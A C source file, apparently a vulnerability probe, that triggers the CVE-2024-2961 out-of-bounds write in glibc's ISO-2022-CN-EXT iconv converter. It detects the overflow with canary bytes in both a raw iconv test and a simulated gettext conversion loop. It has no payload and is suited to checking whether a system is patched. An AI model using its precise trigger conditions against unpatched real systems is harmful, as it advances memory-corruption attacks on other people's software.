/*
 * CVE-2024-2961 probe for glibc 2.17 (ISO-2022-CN-EXT converter OOB write)
 * + check whether glibc gettext's OUTPUT_CHARSET conversion loop absorbs it.
 *
 * Build: gcc -O1 -o cve2961_probe cve2961_probe.c
 * Run inside a CentOS 7 container (glibc 2.17-317 vulnerable vs 2.17-326 fixed).
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <iconv.h>
#include <errno.h>
#include <stdint.h>

static int utf8_enc(unsigned cp, unsigned char *out)
{
    if (cp < 0x80) { out[0] = (unsigned char)cp; return 1; }
    if (cp < 0x800) { out[0] = 0xC0 | (cp >> 6); out[1] = 0x80 | (cp & 0x3F); return 2; }
    if (cp < 0x10000) { out[0] = 0xE0 | (cp >> 12); out[1] = 0x80 | ((cp >> 6) & 0x3F); out[2] = 0x80 | (cp & 0x3F); return 3; }
    out[0] = 0xF0 | (cp >> 18); out[1] = 0x80 | ((cp >> 12) & 0x3F); out[2] = 0x80 | ((cp >> 6) & 0x3F); out[3] = 0x80 | (cp & 0x3F); return 4;
}

static unsigned ss2_cp = 0, ss3_cp = 0;

static void find_chars(void)
{
    iconv_t cd = iconv_open("ISO-2022-CN-EXT", "UTF-8");
    if (cd == (iconv_t)-1) { perror("iconv_open"); exit(1); }
    for (unsigned cp = 0x80; cp <= 0x10FFFF; cp++) {
        if (cp >= 0xD800 && cp <= 0xDFFF) continue;
        unsigned char in[8]; int il = utf8_enc(cp, in);
        char out[64]; char *ip = (char *)in, *op = out; size_t inl = il, outl = sizeof(out);
        memset(out, 0, sizeof(out));
        size_t r = iconv(cd, &ip, &inl, &op, &outl);
        size_t n = sizeof(out) - outl;
        iconv(cd, NULL, NULL, NULL, NULL); /* reset state */
        if (r == (size_t)-1) continue;
        if (n >= 3 && (unsigned char)out[0] == 0x1b && (unsigned char)out[1] == 0x24 && (unsigned char)out[2] == 0x2a && !ss2_cp) {
            ss2_cp = cp;
            printf("SS2 char U+%04X -> %02x %02x %02x %02x %02x %02x (n=%zu)\n", cp,
                   (unsigned char)out[0], (unsigned char)out[1], (unsigned char)out[2],
                   (unsigned char)out[3], (unsigned char)out[4], (unsigned char)out[5], n);
        }
        if (n >= 3 && (unsigned char)out[0] == 0x1b && (unsigned char)out[1] == 0x24 && (unsigned char)out[2] == 0x2b && !ss3_cp) {
            ss3_cp = cp;
            printf("SS3 char U+%04X -> %02x %02x %02x %02x %02x %02x (n=%zu)\n", cp,
                   (unsigned char)out[0], (unsigned char)out[1], (unsigned char)out[2],
                   (unsigned char)out[3], (unsigned char)out[4], (unsigned char)out[5], n);
        }
        if (ss2_cp && ss3_cp) break;
    }
    iconv_close(cd);
}

/* Part A: raw iconv with exact-size output buffer; canary after buffer. */
static void raw_iconv_test(unsigned cp, const char *tag)
{
    const size_t N = 4096, PAD = 32;
    unsigned char *buf = malloc(N + PAD);
    memset(buf, 0xCC, N + PAD);
    unsigned char in[8]; int il = utf8_enc(cp, in);
    size_t inlen = (N - 1) + il;
    unsigned char *inbuf = malloc(inlen);
    memset(inbuf, 'A', N - 1);
    memcpy(inbuf + N - 1, in, il);

    iconv_t cd = iconv_open("ISO-2022-CN-EXT", "UTF-8");
    char *ip = (char *)inbuf, *op = (char *)buf;
    size_t inl = inlen, outl = N;
    errno = 0;
    size_t r = iconv(cd, &ip, &inl, &op, &outl);
    int e = errno;
    size_t written = N - outl;
    printf("raw[%s] ret=%zd errno=%d(%s) written=%zu  canary_after_buf:", tag, (ssize_t)r, e, strerror(e), written);
    for (size_t i = 0; i < 12; i++) printf(" %02x", buf[N + i]);
    printf("\n");
    iconv_close(cd);
    free(buf); free(inbuf);
}

/* Part B: mimic glibc 2.17 intl/dcigettext.c conversion loop (block 4080,
 * outend = block + freemem_size - sizeof(size_t); realloc + restart on FULL_OUTPUT). */
static void gettext_like_test(unsigned cp)
{
    size_t fsize = 4080;
    unsigned char *blk = malloc(fsize + 32);
    memset(blk, 0xCC, fsize + 32);
    unsigned char in[8]; int il = utf8_enc(cp, in);
    unsigned char *input = malloc(8192);
    /* outbuf starts at freemem+8, outend = freemem+4080-8 -> 4064 bytes usable;
       use 4063 'A' so outptr == outend-1 when the SS2/SS3 char is processed */
    size_t pad = (fsize - sizeof(size_t)) - sizeof(size_t) - 1;
    size_t inlen = pad + il;
    memset(input, 'A', pad);
    memcpy(input + pad, in, il);

    iconv_t cd = iconv_open("ISO-2022-CN-EXT", "UTF-8");
    unsigned char *freemem = blk;
    size_t freemem_size = fsize;
    int round = 0;
    for (;;) {
        round++;
        unsigned char *outbuf = freemem + sizeof(size_t);
        unsigned char *outend = freemem + freemem_size - sizeof(size_t);
        unsigned char *ip = input, *op = outbuf;
        size_t inl = inlen, outl = outend - outbuf;
        errno = 0;
        size_t r = iconv(cd, (char **)&ip, &inl, (char **)&op, &outl);
        int e = errno;
        printf("gettext-like round %d: block=%p fsize=%zu outend_off=%zu ret=%zd errno=%d(%s) outptr_off=%zu\n",
               round, (void *)blk, freemem_size, (size_t)(outend - blk), (ssize_t)r, e, strerror(e), (size_t)(op - blk));
        printf("  bytes at [outend_off .. outend_off+15] (inside block if < fsize):");
        for (size_t i = (size_t)(outend - blk); i < (size_t)(outend - blk) + 16; i++) printf(" %02x", blk[i]);
        printf("\n  canary beyond block [fsize..fsize+7]:");
        for (size_t i = fsize; i < fsize + 8; i++) printf(" %02x", blk[i]);
        printf("\n");
        if (r != (size_t)-1 || e != E2BIG) break;
        /* resize_freemem: malloc_count++, size += 4080, realloc, restart from input start */
        iconv(cd, NULL, NULL, NULL, NULL);
        freemem_size = fsize * (round + 1);
        blk = realloc(blk, freemem_size + 32);
        freemem = blk;
        if (round > 4) break;
    }
    iconv_close(cd);
    free(blk); free(input);
}

int main(void)
{
    printf("== glibc version: ");
    fflush(stdout);
    system("rpm -q glibc 2>/dev/null || ldd --version | head -1");
    find_chars();
    if (ss2_cp) { raw_iconv_test(ss2_cp, "SS2"); gettext_like_test(ss2_cp); }
    if (ss3_cp) { raw_iconv_test(ss3_cp, "SS3"); gettext_like_test(ss3_cp); }
    return 0;
}
